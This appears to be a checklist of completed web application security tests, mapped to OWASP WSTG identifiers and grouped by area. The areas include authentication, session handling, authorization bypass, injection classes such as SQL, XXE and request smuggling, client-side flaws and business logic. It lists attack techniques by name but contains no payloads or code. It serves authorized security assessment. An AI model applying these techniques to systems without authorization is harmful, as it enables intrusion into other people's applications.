- Information disclosure checked: error responses probed for stack traces, debug output, internal paths (INFO-02)
- Webserver metafiles checked (robots.txt, sitemap.xml, .well-known) (INFO-03)
- Backup and unreferenced files probed (.bak, .old, .git/, .env) (CONF-04)
- Admin interfaces discovered and tested for default credentials (CONF-05)
- HTTP methods tested on key endpoints (OPTIONS, TRACE, PUT, DELETE) (CONF-06)
- Security headers and TLS assessed in a single consolidated finding (CSP, HSTS, CORS, X-Frame-Options, TLS) (CONF-07, CRYP-01)
- Account enumeration tested on login, registration, and password reset (IDNT-04)
- File extension handling tested for sensitive file disclosure (CONF-03)
- Subdomain takeover checked for dangling DNS records (CONF-10)
- Web cache deception tested on CDN-fronted authenticated pages (CONF-13)

Automated baseline:
- Automated baseline completed (consolidated security headers + TLS finding, auth enforcement)
- If API schema provided, all documented endpoints covered
- If SAST/DAST findings ingested, every finding with a reachable HTTP endpoint tested with dynamic probes

Authentication and session management (WSTG-ATHN, WSTG-SESS):
- Authentication flow mapped and tested for bypass (step-skipping, token replay, redirect_uri, state/nonce) (ATHN-04)
- Account lockout mechanism tested for bypass and DoS (ATHN-03)
- Password change and reset flows tested for token reuse, user enumeration, and bypass (ATHN-09)
- OAuth-specific: PKCE downgrade, scope escalation, code replay, client credential leakage (ATHZ-05)
- Session management assessed: multi-sample token collection, structural analysis, randomness, cookie attributes (SESS-01)
- Session fixation tested: pre/post-login token comparison (SESS-03)
- Logout tested: session tokens invalidated server-side after logout (SESS-06)
- Session timeout tested: tokens expire after reasonable inactivity (SESS-07)
- JWT tested if present: alg:none, algorithm confusion, signature bypass, expiration enforcement (SESS-10)
- Concurrent sessions tested: unlimited sessions from different IPs on sensitive apps (SESS-11)
- Cookie attributes verified on session cookies (Secure, HttpOnly, SameSite)
- Rate limiting verified on login and sensitive endpoints
- CSRF tested: token validation, SameSite bypass, Content-Type enforcement (SESS-05)
- Session puzzling tested for variable overloading across flows (SESS-08)

Authorization (WSTG-ATHZ):
- Auth enforcement validated systematically across available credential roles via access control matrix
- Authorization bypass tested: unauthenticated, horizontal, vertical, header bypass (X-Original-URL, X-Rewrite-URL, IP-spoofing headers) (ATHZ-02)
- IDOR tested on endpoints with object ID parameters: DB records, system operations, files, functionality references (ATHZ-04)
- Authorization boundaries tested with cross-user requests on sensitive endpoints
- Directory traversal / file include tested on file-referencing parameters (ATHZ-01)

Injection and input validation (WSTG-INPV):
- Client-side findings (reflected XSS, stored XSS, DOM XSS) validated via browser automation with screenshot evidence (INPV-01, INPV-02, INPV-11)
- Stored XSS tested through application UI forms where the app accepts user-created data
- SQL injection tested where indicated: error-based, blind boolean, blind time-based, UNION, OOB, NoSQL (INPV-05)
- Server-side injection tested where indicated: command injection (INPV-12), template injection (INPV-18), host header injection (INPV-17)
- HTTP parameter pollution tested on endpoints with multiple parameters (INPV-04)
- XML/XXE injection tested on XML-accepting endpoints with OOB callbacks (INPV-07)
- HTTP request smuggling tested on endpoints behind reverse proxies (INPV-16)
- HTTP response splitting tested on header-reflected input (INPV-15)
- Mass assignment tested on object creation/update endpoints (INPV-20)
- File upload endpoints tested for type validation bypass and path traversal
- Blind vulnerability classes tested with OOB callbacks where available
- Open redirects tested on redirect parameters
- CSV injection tested on export features for formula prefix sanitization (INPV-21)

Client-side (WSTG-CLNT):
- CSRF tested via browser automation with screenshot evidence (CLNT-03/SESS-05)
- CSS injection tested where user input reaches style contexts (CLNT-05)
- Web messaging (postMessage) tested for missing origin validation (CLNT-11)
- Reverse tabnabbing tested on target="_blank" links without rel="noopener" (CLNT-14)
- Clickjacking protection verified (X-Frame-Options or CSP frame-ancestors) (CLNT-09)
- Browser storage (localStorage, sessionStorage) checked for sensitive data (CLNT-12)
- XSSI tested on authenticated JSON/JSONP endpoints for cross-origin data leakage (CLNT-13)
- Client-side template injection tested on SPA frameworks (CLNT-15)

Sensitive data and cryptography (WSTG-CRYP):
- Sensitive data not exposed in URL parameters (tokens, credentials, PII)
- Cache-Control headers set on sensitive responses
- Excessive data exposure checked on API responses — unnecessary fields returned (APIT-03)

Business logic and error handling (WSTG-BUSL, WSTG-ERRH):
- Workflow step-skipping and function abuse tested on multi-step processes (BUSL-01)
- Data integrity validated: read-only fields, hidden values, ownership parameters (BUSL-08)
- Error handling tested for fail-open behavior (malformed tokens, unexpected inputs) (ERRH-01)

Other:
- WebSocket endpoints tested for auth enforcement and input injection
- GraphQL endpoints tested for depth/complexity limits and batching (if present)
- If source code available, cross-referenced with HTTP behavior for confirmed findings
